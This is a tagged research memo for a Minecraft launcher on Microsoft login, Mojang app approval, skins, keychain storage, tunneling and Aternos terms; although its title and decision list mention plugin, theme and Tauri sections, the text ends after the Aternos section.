# Accounts, skins, tunneling, Aternos, plugin/theme security, Tauri: verified research

Checked on 2026-12-27.

How to read the tags:

- **VERIFIED**: read in a primary source (official docs, shipped source code, the official Minecraft client jar) or observed on a live public endpoint during this research. "source-read" means the behaviour is derived from code and was not exercised at runtime.
- **UNVERIFIED**: general knowledge, a third-party claim, or something that needs a real account or a runtime test. Confirm before relying on it.

minecraft.wiki pages were read through a page reader and the wiki API; the site answers plain `curl` with 403.

No login was performed. Anything that needs a valid Minecraft token was only checked up to its 401/403 behaviour.

## 0. Decisions that affect the product

1. **Offline accounts must be gated behind a verified owner account.** The Mojang AppID form says apps must verify ownership and require authentication "before enabling gameplay or access to servers", and that apps that bypass it are not approved. An ungated "play offline" button puts the approval at risk. Prism's gate is the working precedent. (1.2, 1.8)
2. **Register the Azure app and submit the form before writing login UI.** Until approval, the last login step fails with 403. (1.2)
3. **Upload skins with multipart, not the JSON `url` form.** The JSON form was blocked at Mojang's edge in our probes. (2.1)
4. **Aternos: link-out only.** Its ToS bans automation, and it now has its own partner launcher, Dawn. (5)
5. **playit.gg: optional, user's own account, downloaded only on consent.** Version 2.x has a documented mode for running the daemon as a child of another program. The default way needs no account: relays of e4mc, then bore.pub. (4.1, 4.4)
6. **Plugins: Rust enforces permissions, and plugin code must never run in the launcher's own webview realm.** On Windows, Tauri's IPC scripts are injected into every iframe, and any registered custom URI scheme counts as a *local* origin. (6)
7. **Themes: design tokens by default.** Raw CSS is opt-in and sanitized. (7)

---

## 1. Microsoft login for Minecraft

### 1.1 Endpoints and shapes

Tenant is `consumers`. VERIFIED: live OIDC metadata at <https://login.microsoftonline.com/consumers/v2.0/.well-known/openid-configuration>.

| Step | Request |
|---|---|
| Authorize | `GET https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize` |
| Device code | `POST https://login.microsoftonline.com/consumers/oauth2/v2.0/devicecode` |
| Token / refresh | `POST https://login.microsoftonline.com/consumers/oauth2/v2.0/token` |
| Xbox Live | `POST https://user.auth.xboxlive.com/user/authenticate` |
| XSTS | `POST https://xsts.auth.xboxlive.com/xsts/authorize` |
| Minecraft | `POST https://api.minecraftservices.com/authentication/login_with_xbox` |
| Ownership | `GET https://api.minecraftservices.com/entitlements/mcstore` |
| Profile | `GET https://api.minecraftservices.com/minecraft/profile` |

**Scopes**: `XboxLive.signin offline_access`. VERIFIED: XMCL requests both `XboxLive.offline_access` and `offline_access`; Prism and Pandora request `XboxLive.signin XboxLive.offline_access` ([Prism MSAStep.cpp](https://github.com/PrismLauncher/PrismLauncher/blob/develop/launcher/minecraft/auth/steps/MSAStep.cpp), [Pandora authenticator.rs](https://github.com/Moulberry/PandoraLauncher/blob/master/crates/auth/src/authenticator.rs)). `common` or a tenant ID fails; work/school accounts cannot be used. VERIFIED ([wiki](https://minecraft.wiki/w/Microsoft_authentication)).

**Flow A: authorization code + PKCE + loopback**

1. Bind a listener on `127.0.0.1` with an ephemeral port.
2. Open the *system browser* at the authorize URL with `client_id`, `response_type=code`, `redirect_uri=http://localhost:<port>`, `scope`, `state` (random), `code_challenge`, `code_challenge_method=S256`, `prompt=select_account`.
3. Check `state`, then POST form data to the token endpoint: `client_id`, `grant_type=authorization_code`, `code`, `redirect_uri` (identical), `code_verifier`. A public client sends no secret.

Loopback rules, VERIFIED ([Entra redirect URI docs](https://learn.microsoft.com/en-us/entra/identity-platform/reply-url#localhost-exceptions)):

- For `http://localhost`, the port is ignored when matching. The path is not, so register exactly the path you send.
- `[::1]` is not supported.
- `127.0.0.1` is recommended over `localhost`, but the portal text box refuses `http://127.0.0.1`; it must be added by editing `replyUrlsWithType` in the manifest.

Rust building block: `oauth2` 5.0.0, the crate Pandora uses for this flow. VERIFIED.

**Flow B: device code** (headless, broken browser handoff, Steam Deck)

- `POST /devicecode` with `client_id`, `scope` returns `device_code`, `user_code`, `verification_uri`, `expires_in` (default 15 min), `interval`, `message`. VERIFIED ([docs](https://learn.microsoft.com/en-us/entra/identity-platform/v2-oauth2-device-code)).
- `verification_uri_complete` is **not** returned: show the code and a copy button. VERIFIED.
- Poll `/token` with `grant_type=urn:ietf:params:oauth:grant-type:device_code`, `client_id`, `device_code`. Handle `authorization_pending`, `authorization_declined`, `bad_verification_code`, `expired_token`. VERIFIED. Also handle `slow_down` (add 5 s) and double the interval on timeouts, as Prism does. VERIFIED (Prism source).
- A bad client ID returns HTTP JSON `{"error":"unauthorized_client","error_description":"AADSTS700038: ..."}`. VERIFIED (live).

**Xbox Live** body, VERIFIED (wiki, Pandora):

```json
{"Properties":{"AuthMethod":"RPS","SiteName":"user.auth.xboxlive.com","RpsTicket":"d=<MS access token>"},
 "RelyingParty":"http://auth.xboxlive.com","TokenType":"JWT"}
```

Response: `IssueInstant`, `NotAfter`, `Token`, `DisplayClaims.xui[0].uhs`.

**XSTS** body, VERIFIED:

```json
{"Properties":{"SandboxId":"RETAIL","UserTokens":["<XBL token>"]},
 "RelyingParty":"rp://api.minecraftservices.com/","TokenType":"JWT"}
```

Same response shape. Check that `uhs` equals the one from the previous step (Prism does). A garbage token returns an error with an **empty body**, so never assume `XErr` JSON exists. VERIFIED (live).

**Minecraft** body: `{"identityToken":"XBL3.0 x=<uhs>;<xsts>"}`. Response: `username` (not the profile UUID), `roles`, `access_token`, `token_type`, `expires_in: 86400`. VERIFIED (wiki).

Alternative used by Prism: `POST /launcher/login` with `{"xtoken":"XBL3.0 x=...;...","platform":"PC_LAUNCHER"}`, then `GET /entitlements/license?requestId=<uuid>`. VERIFIED (Prism source; the endpoint answers 401 JSON to a bad token). Start with `login_with_xbox`, which is the better documented one.

**Ownership**: `entitlements/mcstore` returns `items[]` containing `product_minecraft` / `game_minecraft` when owned, empty when not. VERIFIED (wiki). `minecraft/profile` returns `id`, `name`, `skins[]`, `capes[]`, or 404 `NOT_FOUND`.

- Owns the game + profile 404 = no username chosen yet: send the user to minecraft.net.
- Game Pass users must have opened the official launcher once. VERIFIED (wiki).
- Do not decide ownership from `mcstore` alone for Game Pass. Treat "profile exists" as the practical signal. UNVERIFIED (needs a Game Pass account).

**Player certificates** (`/player/certificates`): the game requests these itself. The launcher does not need them. UNVERIFIED in this pass; no launcher read here calls it during login.

### 1.2 Mojang approval of new Azure app IDs

- New apps are manually reviewed and added to an allow list. Existing apps kept access. VERIFIED: [help article 16254801392141](https://help.minecraft.net/hc/en-us/articles/16254801392141), created 2023-05-30, last edited 2026-03-11. (The web page renders its text with JavaScript; the text was read from the public Zendesk JSON.) Contact: `enforce@minecraft.net`.
- Form: <https://aka.ms/mce-reviewappid>, active, last modified **2026-12-24**. VERIFIED (public form definition). Its text says:
  - Read the EULA and Usage Guidelines first.
  - "Applications must verify the user's game ownership and require authentication before enabling gameplay or access to servers or sites. Applications that bypass or disable authentication, ownership or license checks, or other safety features will not be approved. This requirement applies regardless of server configuration."
  - New application names **must not include** Mojang, Minecraft, Microsoft, Live, Xbox, Discord or Hypixel. "Pumice" is fine; "Pumice Minecraft Launcher" is not.
  - Submissions are reviewed **weekly**; duplicates do not speed it up.
- Form fields: EULA confirmation, contact email (cross-checked against the Azure portal), request type "New AppID for Approval", application name, application (client) ID, tenant ID (required for new apps), website/domain, justification (no valid justification = not reviewed), other information. VERIFIED.
- Unapproved error: **403** with `Invalid app registration, see https://aka.ms/AppRegInfo`. VERIFIED as reported by a developer in Feb 2026 ([Microsoft Q&A](https://learn.microsoft.com/en-us/answers/questions/5768276/how-to-get-xboxlive-signin-permission-for-azure-ap)); `aka.ms/AppRegInfo` redirects to the help article (live). The wiki places the 403 at `api.minecraftservices.com`, meaning Microsoft, Xbox and XSTS steps already succeed. Not reproduced here.
- The accepted answer in that Q&A thread (join ID@Xbox and submit a game) contradicts Mojang's own article. Ignore it.
- How long approval really takes, and whether hobby launchers are routinely accepted: UNVERIFIED. Only "reviewed weekly" is documented.

### 1.3 What other launchers do about client IDs

| Launcher | Client ID | Notes |
|---|---|---|
| Prism | own, `c36a9fb6-4f2a-41ff-90bd-ae7cc92031eb` | CMake option `Launcher_MSA_CLIENT_ID`; comment asks rebrands to change it |
| Pandora | own, `e5226706-5096-431d-9516-ae48fe263401` | constant; loopback `http://localhost:3160/auth` |
| XMCL | own, `1363d629-5b06-48a9-a5fb-c65de945f13e` | MSAL, loopback or device code |
| Modrinth App | `00000000402b5328` with SISU + `login.live.com/oauth20_desktop.srf`, title ID `1794566092` | not an Azure GUID; signed device-token flow |

All VERIFIED in source. `00000000402b5328` being the official launcher's ID: UNVERIFIED here, widely documented.

**Recommendation**: own ID, build-time variable `PUMICE_MSA_CLIENT_ID`, no fallback to anyone else's ID. A client ID is not a secret. Builds without one should disable Microsoft login with a clear message. Do not copy another project's ID or the official launcher's.

### 1.4 Steps for the project owner

1. Get a directory (tenant). Since June 2024, apps cannot be registered on a bare personal account. VERIFIED ([breaking changes](https://learn.microsoft.com/en-us/entra/identity-platform/reference-breaking-changes)). In practice: sign up for Azure. Sign-up may ask for a card. UNVERIFIED.
2. <https://entra.microsoft.com> > Entra ID > App registrations > New registration. VERIFIED ([quickstart](https://learn.microsoft.com/en-us/entra/identity-platform/quickstart-register-app)).
3. Name: `Pumice` (respect the banned words).
4. Supported account types: **Personal accounts only**. VERIFIED as an available option.
5. Authentication > add platform "Mobile and desktop applications" > redirect URI `http://localhost`. UNVERIFIED (portal labels move).
6. Authentication > "Allow public client flows": **Yes** (needed for device code). UNVERIFIED label. Do **not** create a client secret.
7. Do not look for `XboxLive.signin` under API permissions; it is requested at runtime. UNVERIFIED.
8. Copy the Application (client) ID and Directory (tenant) ID.
9. Do one test login. Expect Microsoft, Xbox and XSTS to succeed and the Minecraft step to return 403.
10. Have a public repo or site with a clear description, then submit the form with the same email as the Azure account. In the justification, state that ownership is verified before play.
11. Wait for the weekly review and retry.

### 1.5 XErr codes

XSTS returns HTTP 401 with `{"Identity","XErr","Message","Redirect"}`. Send `Content-Type: application/json`.

| XErr | Meaning | UI action |
|---|---|---|
| 2148916227 | Banned by Xbox | Explain, link Xbox enforcement |
| 2148916229 | Guardian has not allowed online play | <https://account.microsoft.com/family/> |
| 2148916233 | No Xbox profile | Create one at <https://signup.live.com/signup> |
| 2148916234 | Xbox terms not accepted | Sign in on xbox.com and accept |
| 2148916235 | Xbox not available in the region | Explain |
| 2148916236 | Proof of age required (wiki: South Korea) | <https://login.live.com/login.srf> |
| 2148916237 | Prism/prismarine-auth: playtime limit reached. The wiki lists it with **no** explanation | Generic message plus the code |
| 2148916238 | Under 18, must be added to a family by an adult | Family link |
| 2148916262 | Invalid request or expired Xbox token | Restart the chain once |

VERIFIED against [Prism](https://github.com/PrismLauncher/PrismLauncher/blob/develop/launcher/minecraft/auth/steps/XboxAuthorizationStep.cpp), [prismarine-auth](https://github.com/PrismarineJS/prismarine-auth/blob/master/src/common/Constants.js) and the wiki. These are community mappings; no Microsoft page listing them was found. Always show the raw code for unknown values.

Also handle `login_with_xbox` 403 with `details.reason = ACCOUNT_SUSPENDED`. VERIFIED (wiki).

### 1.6 Token lifetimes and refresh

- Microsoft access token: about 1 h (`expires_in` 3599 in the docs' example). VERIFIED. Use the returned value.
- Refresh token: rotates on every use; the old one is not revoked, delete it. VERIFIED ([docs](https://learn.microsoft.com/en-us/entra/identity-platform/refresh-tokens)). The documented 90 days covers Entra user types; for personal accounts it is UNVERIFIED. It can be revoked at any time.
- XBL / XSTS: use `NotAfter`. Correct for clock skew with `IssueInstant` (Pandora does).
- Minecraft token: 86400 s. VERIFIED (wiki).
- Refresh = refresh grant, then repeat XBL > XSTS > Minecraft.

Rules for implementers: one refresh at a time per account; persist the new refresh token **before** using it; `invalid_grant` = needs sign-in; network error = keep the account and allow play with the cached profile; store the `client_id` next to the refresh token, because tokens are bound to it (Prism and Pandora both do this). Refresh when under a few hours remain at launch, so the token outlives the session.

### 1.7 Error handling

Mojang and Xbox endpoints can return an empty body, or an HTML page from the CDN, instead of JSON. VERIFIED (live). Branch on status first, parse JSON second.

### 1.8 Offline accounts

- Prism refuses to add an offline account until a Microsoft account that owns Minecraft exists: "You must add a Microsoft account that owns Minecraft before you can add an offline account." VERIFIED ([AccountListPage.cpp](https://github.com/PrismLauncher/PrismLauncher/blob/develop/launcher/ui/pages/global/AccountListPage.cpp)).
- **Recommendation**: same gate, checked in Rust (not only hidden in the UI). Say so in the approval form.
- **Offline UUID**: `UUID.nameUUIDFromBytes(("OfflinePlayer:" + name).getBytes(UTF_8))` = MD5, then version 3 and IETF variant bits. VERIFIED in the 26.4.1 client (`UUIDUtil.createOfflinePlayerUUID`). Rust: do **not** use `Uuid::new_v3`, which prepends a namespace. Use:

```rust
let mut b: [u8; 16] = md5::compute(format!("OfflinePlayer:{name}")).0;
b[6] = (b[6] & 0x0f) | 0x30;
b[8] = (b[8] & 0x3f) | 0x80;
```

Test vectors (computed): `Notch` = `b50ad385-829d-3141-a216-7e7d7539ba7f`, `Steve` = `5627dd98-e6be-3c21-b8a8-e92344183641`, `Player` = `a01e3843-e521-3998-958a-f459800e4d11`. The name is case-sensitive.

---

## 2. Skins

### 2.1 API

Base `https://api.minecraftservices.com`, header `Authorization: Bearer <MC token>`. Endpoints VERIFIED against the [Mojang API wiki page](https://minecraft.wiki/w/Mojang_API) and [Prism SkinRequests.cpp](https://github.com/PrismLauncher/PrismLauncher/blob/develop/launcher/minecraft/skins/SkinRequests.cpp).

| Action | Request |
|---|---|
| Read | `GET /minecraft/profile` |
| Upload file | `POST /minecraft/profile/skins`, multipart: `variant` = `classic` or `slim`, `file` = PNG (`image/png`) |
| Set by URL | `POST /minecraft/profile/skins`, JSON `{"variant":"classic","url":"..."}` (see warning) |
| Reset skin | `DELETE /minecraft/profile/skins/active` |
| Show cape | `PUT /minecraft/profile/capes/active`, JSON `{"capeId":"<uuid>"}` |
| Hide cape | `DELETE /minecraft/profile/capes/active` |

All return the profile: `skins[]` with `id`, `state` (`ACTIVE`/`INACTIVE`), `url`, `variant` (`CLASSIC`/`SLIM`, uppercase in responses); `capes[]` with `id`, `state`, `url`, `alias`. PUT with a cape the user does not own: 400.

**Warning, VERIFIED live**: with an invalid token, the multipart POST reaches the API and gets a 401 JSON. *Every* JSON POST to the same path (any URL, even `{}`, two user agents) gets **403 HTML "The request is blocked"** from the CDN. Whether it also happens with a valid token is UNVERIFIED. Use multipart always; for "skin from URL", download, validate and re-upload.

Rate limits: most endpoints about 200 requests per 2 minutes per IP. VERIFIED (wiki, not official). No specific number for skin changes was found: disable the button while a request runs, back off on 429.

Validate locally before upload: PNG, 64x64 or 64x32, small file size.

### 2.2 Public lookup

- Name to UUID: `GET /minecraft/profile/lookup/name/{name}`. VERIFIED (live).
- Textures: `GET https://sessionserver.mojang.com/session/minecraft/profile/{uuid}`; add `?unsigned=false` for signatures. `properties[0].value` is Base64 JSON with `textures.SKIN.url`, optional `textures.SKIN.metadata.model = "slim"`, optional `textures.CAPE.url`. VERIFIED (live).
- Texture URLs are `http://textures.minecraft.net/texture/<hash>`; the same path works over **https**. VERIFIED (live). Rewrite to https and cache by hash: content never changes for a given hash.

### 2.3 PNG layout (64x64)

Texture offsets and box sizes VERIFIED in the 26.4.1 client (`HumanoidModel`, `PlayerModel`); face formula VERIFIED against the source rectangles used by the client's legacy converter.

For a box with offset `(u,v)` and size `w,h,d`, faces as `(x, y, width, height)`:

| Face | Rect |
|---|---|
| top | `(u+d, v, w, d)` |
| bottom | `(u+d+w, v, w, d)` |
| right (player's right) | `(u, v+d, d, h)` |
| front | `(u+d, v+d, w, h)` |
| left | `(u+d+w, v+d, d, h)` |
| back | `(u+2d+w, v+d, w, h)` |

| Part | Base (u,v) | Overlay (u,v) | w,h,d wide | w,h,d slim | Overlay inflate |
|---|---|---|---|---|---|
| Head | 0,0 | 32,0 | 8,8,8 | same | 0.5 |
| Body | 16,16 | 16,32 | 8,12,4 | same | 0.25 |
| Right arm | 40,16 | 40,32 | 4,12,4 | **3**,12,4 | 0.25 |
| Left arm | 32,48 | 48,48 | 4,12,4 | **3**,12,4 | 0.25 |
| Right leg | 0,16 | 0,32 | 4,12,4 | same | 0.25 |
| Left leg | 16,48 | 0,48 | 4,12,4 | same | 0.25 |

Expanded front faces (for quick checks): head `(8,8,8,8)`, hat `(40,8,8,8)`, body `(20,20,8,12)`, right arm `(44,20,4|3,12)`, left arm `(36,52,4|3,12)`, right leg `(4,20,4,12)`, left leg `(20,52,4,12)`. Slim right arm back is `(51,20,3,12)`, not `(52,...)`.

### 2.4 Legacy 64x32 conversion

VERIFIED in the 26.4.1 client (`SkinTextureDownloader.processLegacySkin`). Any size other than 64x64 or 64x32 is rejected.

1. New 64x64 image, copy the source on top, clear `(0,32,64,32)`.
2. Copy with **horizontal mirror**, source to destination:
   - Leg: `(4,16,4,4)`>`(20,48)`, `(8,16,4,4)`>`(24,48)`, `(0,20,4,12)`>`(24,52)`, `(4,20,4,12)`>`(20,52)`, `(8,20,4,12)`>`(16,52)`, `(12,20,4,12)`>`(28,52)`
   - Arm: `(44,16,4,4)`>`(36,48)`, `(48,16,4,4)`>`(40,48)`, `(40,20,4,12)`>`(40,52)`, `(44,20,4,12)`>`(36,52)`, `(48,20,4,12)`>`(32,52)`, `(52,20,4,12)`>`(44,52)`
3. Force alpha to opaque for x0..x1, y0..y1: `(0,0)-(32,16)`, `(0,16)-(64,32)`, `(16,48)-(48,64)`. Step 3 applies to **all** skins.
4. Legacy only: in `(32,0)-(64,32)`, if no pixel has alpha below 128, make the whole region transparent (otherwise an opaque hat box appears).

Preview: `skinview3d` 3.4.2 (npm). VERIFIED version.

### 2.5 Offline skin without mods: yes, with a resource pack

Offline players get a built-in default skin picked from their UUID. Those textures are ordinary assets, so a generated resource pack can replace the exact one the game will pick.

**1.19.3 to 26.4.1.** VERIFIED by disassembling 1.19.3, 1.20.1, 1.21.11 (formula) and 26.4.1 (formula and names). `index = floorMod(uuid.hashCode(), 18)`:

```
 0 slim/alex    1 slim/ari     2 slim/efe    3 slim/kai    4 slim/makena  5 slim/noor
 6 slim/steve   7 slim/sunny   8 slim/zuri   9 wide/alex  10 wide/ari    11 wide/efe
12 wide/kai    13 wide/makena 14 wide/noor  15 wide/steve 16 wide/sunny  17 wide/zuri
```

Path: `assets/minecraft/textures/entity/player/<slim|wide>/<name>.png`.

**1.8 to 1.19.2.** VERIFIED (1.8.9, 1.16.5, 1.19.2): `(uuid.hashCode() & 1) == 1` gives slim `assets/minecraft/textures/entity/alex.png`, otherwise wide `.../entity/steve.png`.

**1.7.10 and older.** Only `.../entity/steve.png`, and the built-in is 64x32: supply a 64x32 image, wide only. VERIFIED (1.7.10).

`java.util.UUID.hashCode()`:

```rust
let (hi, lo) = uuid.as_u64_pair();
let x = hi ^ lo;
let hash = ((x >> 32) as i32) ^ (x as i32);
let index = hash.rem_euclid(18) as usize;
```

Test vectors: `Notch` > 4 (slim/makena), `jeb_` > 1 (slim/ari), `Steve` > 11 (wide/efe), `Player` > 13 (wide/makena), `Pumice` > 7 (slim/sunny). Pre-1.19.3: `Notch` steve, `Steve` alex.

Limits:

- **The arm model is fixed by the UUID.** The file replaces pixels, not geometry. If the user's skin is wide and the slot is slim, convert the arm pixels or warn.
- Only this client sees it, and every *other* player on the same default slot looks the same locally. Override only the one computed slot, never all 18.
- Do not invent a UUID to pick a slot. Only singleplayer uses the launcher-supplied profile; offline-mode servers recompute the UUID from the name. Singleplayer branch VERIFIED (source-read, `ServerLoginPacketListenerImpl`).
- Must be 64x64 for 1.8+: the legacy conversion runs on downloaded skins, not on pack textures. UNVERIFIED at runtime; convert first anyway.
- End-to-end rendering in game was not run. UNVERIFIED: test one version per range.

Pack details: `pack.mcmeta` uses `pack_format` up to 1.21.8, and `min_format`/`max_format` in newer formats ([wiki](https://minecraft.wiki/w/Pack.mcmeta)). Exact switch version UNVERIFIED. Read the number from `version.json` in the client jar: `pack_version` is an int (1.16.5: `6`), `{"resource":15,...}` (1.20.1), or `{"resource_major":104,"resource_minor":0,...}` (26.4.1: 104.0; 1.21.11: 75.0). VERIFIED. Enable it through `resourcePacks` in `options.txt` (`file/<name>.zip`), merging with the user's list. UNVERIFIED format; copy what the game writes.

Alternatives rejected: authlib-injector (Java agent plus fake auth server, a poor fit with the approval terms) and skin mods (loader-specific).

---

## 3. OS keychain from Rust

### 3.1 State of the `keyring` crate

The crate was split up. Older examples using `features = ["windows-native", ...]` are v3 only. All VERIFIED (crates.io, published crate sources).

| Crate | Version | Notes |
|---|---|---|
| `keyring` | **4.2.0** (2026-08-29), MSRV 1.88 | default feature `v1`; `5.0.0-alpha.2` published 2026-12-27 |
| `keyring-core` | 1.1.1 | API and errors |
| `windows-native-keyring-store` | 1.1.0 | Credential Manager |
| `apple-native-keyring-store` | 1.0.3 | feature `keychain` |
| `zbus-secret-service-keyring-store` | 2.0.0 | Secret Service, async zbus |
| `dbus-secret-service-keyring-store` | 1.1.0 | Secret Service, libdbus |
| `linux-keyutils-keyring-store` | 1.0.0 | kernel keyring, not persistent across reboot (UNVERIFIED) |

`keyring = "4.2"` with defaults is enough: Keychain on macOS, Credential Manager on Windows, Secret Service on Linux. Its docs recommend linking `keyring-core` plus chosen stores for anything beyond get/set. v5 changes the API again (no default features, `AutoEntry`): pin `4.2` and wrap it in our own `SecretStore` trait.

```rust
let entry = keyring::Entry::new("dev.pumice.launcher", "vault-key")?;
entry.set_secret(&key)?;          // bytes
let status = keyring::Entry::store_status(); // Err = no usable store
```

### 3.2 Windows limits

- `CRED_MAX_CREDENTIAL_BLOB_SIZE` is enforced; larger returns `Error::TooLong`. VERIFIED (crate source). The value is 2560 bytes. UNVERIFIED here (Windows SDK constant).
- `set_password` stores **UTF-16**, so the limit is about 1280 characters. `set_secret` stores raw bytes. VERIFIED.
- Default persistence is *Enterprise*, which can roam in domains; `Local` can be requested through modifiers. VERIFIED.

Microsoft refresh tokens and Minecraft/XSTS JWTs can exceed this, so do not store them directly.

### 3.3 Recommendation: envelope encryption

- Keychain holds one random 32-byte key (`set_secret`).
- `accounts.vault` holds all tokens, encrypted with XChaCha20-Poly1305, random nonce, account ID as associated data, written atomically.

One keychain item, no size limit, one macOS prompt at most. Tokens never go to the webview: commands return account name, UUID and status only.

### 3.4 Linux without Secret Service

Check `store_status()`. If unavailable (no gnome-keyring/KWallet, headless, some Flatpaks): keep the session in memory and **tell the user**. Offer an explicit choice: "Do not remember me", or a passphrase-derived key (Argon2id). Never silently write plaintext. `keyring` 5 alpha adds `file` and `portal` stores for this; not stable yet. VERIFIED (manifest).

---

## 4. Tunneling

Minecraft Java is raw TCP, and friends use an unmodified client. That rules out anything HTTP-only or that needs software on the friend's side.

### 4.1 playit.gg

VERIFIED from the [playit-agent repo](https://github.com/playit-cloud/playit-agent) (2026-12-22), releases API, [terms](https://playit.gg/terms/) and [support pages](https://playit.gg/support/playit-premium/).

- Agent: Rust, **BSD-2-Clause**, latest **v2.1.1** (2026-12-15). Supported lines: 1.2.x and 2.0.x+.
- **Embedding mode**, documented in the README: `playitd --ipc stdio --secret-path <file> --log-path <file>`. Newline-delimited JSON on stdin/stdout, no socket, and closing stdin stops the daemon. IPC version 3. Requests: `subscribe`, `get_status`, `get_state`, `stop`, `set_secret`, `reset_secret`, `get_secret_path`, `get_account_login_url`. States: `waiting_for_secret`, `has_invalid_secret`, `disabled_over_limit`, `starting`, `running`, `stopping`, `error`. Tunnel state includes `display_address`.
- **Claim flow** (used by the official CLI; base `https://api.playit.gg`):
  1. Code = 5 random bytes as hex. Open `https://playit.gg/claim/<code>` in the browser.
  2. Poll `POST /claim/setup` `{"code","agent_type":"self-managed","version"}`: `WaitingForUserVisit`, `WaitingForUser`, `UserAccepted`, `UserRejected`.
  3. `POST /claim/exchange` `{"code"}` returns `{"secret_key"}`.
  4. Later calls use `Authorization: Agent-Key <secret>`.
- Tunnel creation endpoints exist in the client (`/v1/tunnels/create`, tunnel type `minecraft-java`), but the agent itself never calls them. Whether an agent key may create tunnels is UNVERIFIED. Fallback: send the user to the playit website for that step.
- Assets (v2.1.1): `playitd-windows-x86_64-signed.exe`, `playitd-windows-x86-signed.exe`, `playit-linux-amd64`, `playit-linux-aarch64`, `playit-linux-armv7`, `playit-linux-i686`, `playit-macos-universal.tar.gz` (contains `playit` and `playitd`), plus `.msi`, `.pkg`, `.deb`, `.rpm`, `.apk`. **No Windows ARM64 build.** On Linux, `playit-linux-<arch>` **is** the `playitd` daemon (the release workflow copies `playitd` to that name), while `playit-cli-linux-<arch>` is the CLI; so use `playit-linux-*` with `--ipc stdio`. VERIFIED ([build-release.yml](https://github.com/playit-cloud/playit-agent/blob/master/.github/workflows/build-release.yml)).
- Free plan: 4 ports (Premium: 16), global anycast; regional tunnels and custom TCP/UDP are Premium. Minecraft Java is free. VERIFIED.
- Terms (2026-02-20): users 13+; §3.1 no circumventing limits, including API calls; **§3.4 no redistributing, bundling or white-labelling the service without prior written consent**.
- No public partner program or partner API documentation was found. UNVERIFIED that none exists.

**Reading of §3.4**: every user claiming an agent on *their own* account is ordinary use of their public program: we resell nothing and add no brand. "Bundled" is explicitly named, so Pumice never ships the agent: it is downloaded from their own release after a click, with a link to their terms. Never ship a shared Pumice account or key.

### 4.2 Alternatives

| Option | Friend needs software? | Cost / limits | Verdict |
|---|---|---|---|
| **e4mc** (mod, MIT, Fabric/Forge/NeoForge/Quilt, up to 26.3) | No | free relay, address changes each time, no published terms or promise | **Default.** Pumice speaks its protocol itself (QUIC, ALPN `quiclime`; broker `broker.e4mc.link/getBestRelay`), so nobody installs the mod. VERIFIED live 2026-12-27: about 90 ms end to end |
| **World Host** (mod, MIT) | No with proxy IP | tries UPnP, then relay | Last release 2025-04, up to 1.21.5: stale |
| **UPnP** (`igd-next` 0.18.0; `portmapper` 0.20.3 adds PCP/NAT-PMP) | No | free | Built in, opt-in. Exposes home IP; fails under CGNAT |
| **bore** (MIT, 0.6.0, June 2025) | No | public `bore.pub`, random port, no auth | Last fallback of the default, and "own relay". No SLA. `bore.pub` did not resolve on 2026-12-27 |
| **frp** (Apache-2.0, 0.72.1) / **rathole** (Apache-2.0) | No | own VPS | Advanced users; docs only |
| **ngrok** | No | Free TCP needs a **card on file** (ERR_NGROK_8013); 1 GB out and 5,000 TCP connections/month | Not default |
| **Cloudflare Tunnel** | **Yes**, `cloudflared access tcp` on each client | free | Reject for Java |
| **Tailscale Funnel** | No, but TLS-only on 443/8443/10000 | beta, bandwidth limits | Reject. A normal tailnet works if friends install Tailscale |
| **localtonet** | No | Free: 1 tunnel, sessions may stop after 30 min, 1 GB | Reject |
| **iroh P2P** | **Yes** (Pumice on both sides) | see 4.3 | Good later feature |

VERIFIED: licences, versions and dates (GitHub, Modrinth, crates.io); [ngrok limits](https://ngrok.com/docs/pricing-limits/free-plan-limits) and [ERR_NGROK_8013](https://ngrok.com/docs/errors/err_ngrok_8013); [cloudflared TCP](https://developers.cloudflare.com/cloudflare-one/access-controls/applications/non-http/cloudflared-authentication/arbitrary-tcp/); [Funnel](https://tailscale.com/kb/1223/funnel). localtonet is from search results only: UNVERIFIED. ngrok's own limits page says "needs no credit card", which is about the plan, not TCP.

### 4.3 iroh

- `iroh` **1.7.0** (2026-12-10), MSRV 1.91, MIT/Apache-2.0. **1.0 is out and stable.** VERIFIED.
- `dumbpipe` 0.40.4 already does this: `dumbpipe listen-tcp --host localhost:25565` on the host, `dumbpipe connect-tcp --addr 127.0.0.1:25565 <ticket>` on the friend's side. Copy the pattern with the `iroh` crate; do not ship the binary. VERIFIED (README).
- **Public relays: "development and hobby use only"**, no SLA, rate-limited, only the latest iroh release officially supported, can see IPs and traffic volume but not content. VERIFIED ([docs](https://docs.iroh.computer/iroh-services/relays/public)). Production: self-host `iroh-relay`, or shared relays at $19/month. Relays only carry traffic when hole punching fails.

### 4.4 Recommendation

`TunnelProvider` trait with, in order: **LAN**, **"Invite friends"** (own bore relay if there is one, nearest e4mc relay, its other relays, bore.pub; reconnects by itself), **playit.gg** (opt-in, for an address that stays), **UPnP** (opt-in, with home-IP warning). Rejected: pinggy (its host name shows the home address, 60 minutes), serveo (refused a connection without a key in our test) and localhost.run (made for web pages). Later: iroh "Join a friend" between Pumice users.

Rules for any external binary:

1. Nothing ships in the installer. First use shows name, publisher, licence, download URL, size and terms link, with an explicit confirm.
2. Download from the official GitHub release; pin version and SHA-256 in *our* source, and refuse on mismatch.
3. Prefer an existing install if found.
4. Run as a child process, tied to the server's lifetime; no service, no autostart. Windows: put it in a Job Object so it dies with the launcher.
5. The provider secret goes in the vault (3.3). `--secret-path` needs a file: write it with owner-only permissions in app data, or use `set_secret` over IPC.
6. Warn before exposing an `online-mode=false` server without a whitelist.

---

## 5. Aternos

**Verdict: link-out only. Do not automate.**

- [Terms](https://aternos.gmbh/en/aternos/terms) §5 lists as prohibited: "**Automatically accessing our website or automating actions on our website.**" Also faking player activity, bots, circumventing the idle timeout, and "uploading/downloading external executable files". Penalty: suspension, with data deleted after 7 days. VERIFIED.
- [`NotBex/aternos-discord-bot`](https://github.com/NotBex/aternos-discord-bot): stale copy of sleeyax's bot (last push 2023-05). It asks users to paste `ATERNOS_SESSION` and `ATERNOS_SERVER` **cookies**. Pumice must never do that. VERIFIED.
- [`sleeyax/aternos-api`](https://github.com/sleeyax/aternos-api): archived, "NO LONGER MAINTAINED", cites many bans, says using it breaks the ToS, GPL-3.0. VERIFIED.
- [`python-aternos`](https://github.com/DarkCat09/python-aternos): archived, unmaintained; says Aternos now detects automated requests and sits behind Cloudflare. VERIFIED.
